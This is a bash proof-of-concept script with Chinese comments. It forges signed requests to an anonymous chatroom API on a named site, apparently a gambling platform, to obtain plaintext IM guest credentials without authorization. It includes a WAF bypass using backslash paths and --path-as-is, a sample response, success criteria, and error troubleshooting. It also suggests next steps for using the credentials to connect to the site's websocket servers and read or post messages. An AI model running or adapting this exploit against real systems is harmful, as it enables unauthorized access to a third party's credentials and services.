#!/usr/bin/env bash
# KK 签名网关 chatroom anonymous baseParameters —— 未授权下发明文 IM 访客凭据
# 用法: bash poc_baseParameters_im_leak.sh <BASE> <APPKEY> <SECRET> [SITE_ID] [RESOLVE_IP]
# 例:   bash poc_baseParameters_im_leak.sh https://www.anbo1760.com K8W4FgBG36 <SECRET> 4 213.176.15.134
set -u
BASE="${1:?BASE}"
APPKEY="${2:?APPKEY}"
SECRET="${3:?SECRET}"
SITE_ID="${4:-4}"
RESOLVE_IP="${5:-}"

NONCE=$(head -c 8 /dev/urandom | od -An -tx1 | tr -d ' \n')
TS=$(date +%s)
BODY='{}'
# sha1(JSON.stringify(body)+"|"+nonce+"|"+ts+"|"+secret)
SIGN=$(printf '%s' "${BODY}|${NONCE}|${TS}|${SECRET}" | sha1sum | cut -d' ' -f1)

# 注意: /api 之后的分隔符必须用反斜杠, 且必须 --path-as-is, 否则被 WAF 404
PATH_PART='/api\game\chatroom\anonymous\v1\baseParameters'

CURL_EXTRA=(--path-as-is -sk --noproxy '*')
if [ -n "$RESOLVE_IP" ]; then
  HOST=$(printf '%s' "$BASE" | sed -E 's#^https?://##; s#/.*##')
  CURL_EXTRA+=(--resolve "${HOST}:443:${RESOLVE_IP}")
fi

curl "${CURL_EXTRA[@]}" -X POST "${BASE}${PATH_PART}" \
  -H 'Content-Type: application/json' \
  -H 'TB-CLIENT-TYPE: web_s1' \
  -H 'TB-CLIENT-ORIGTYPE: web' \
  -H "TB-VERSION: v1.0.1" \
  -H "TB-SITE-ID: ${SITE_ID}" \
  -H "TB-TOKEN: " \
  -H "X-KK-APPKEY: ${APPKEY}" \
  -H 'X-KK-SVN: 3' \
  -H "X-KK-NONCE: ${NONCE}" \
  -H "X-KK-TIMESTAMP: ${TS}" \
  -H "X-KK-SIGN: ${SIGN}" \
  -d "$BODY"

# 成功回显样例（结构，值每次不同）:
# {"code":0,"data":{
#   "username":"<32位hex>",
#   "password":"<形如20261104166933的时间戳串>",
#   "clientId":"<HS256 JWT: header eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9 ; payload 含 sub/password/prod:100/rn/exp/iat>",
#   "publicKey":"MFwwDQYJKoZIhvcNAQEB...AwEAAQ==",
#   "address":"wss://im.<IM主域>",
#   "addressArr":["wss://im.<备域1>","wss://im.<备域2>","wss://im.<备域3>","wss://im.<备域4>","wss://im.<备域5>","wss://im.<备域6>"],
#   "globalTopic":"global_topic_100"}}
#
# 判据: code==0 且 data 同时含 username/password/clientId/publicKey/address/addressArr/globalTopic；
#       连续两次调用 username 不同 => 匿名访客身份签发。
#
# 危害边界(已实测):
#   - clientId 不能当 TB-TOKEN 用: 打 chatroom/app 返回 10113; 用已知 secret 重签亦不被接受。
#   - 可继续方向: 用 username/password/clientId 连 wss(address/addressArr),
#     尝试订阅 globalTopic 读公屏 / 发消息(需 websocket 客户端).
#
# 失败排查:
#   404 + "<center>WAF</center>"  -> 忘了 --path-as-is 或用了正斜杠
#   code 10108                    -> 头不全 / 签名串顺序错
#   code 10901                    -> 路径打偏到后台类接口(本接口无需登录态)
#   code 10001                    -> body 不是严格 {}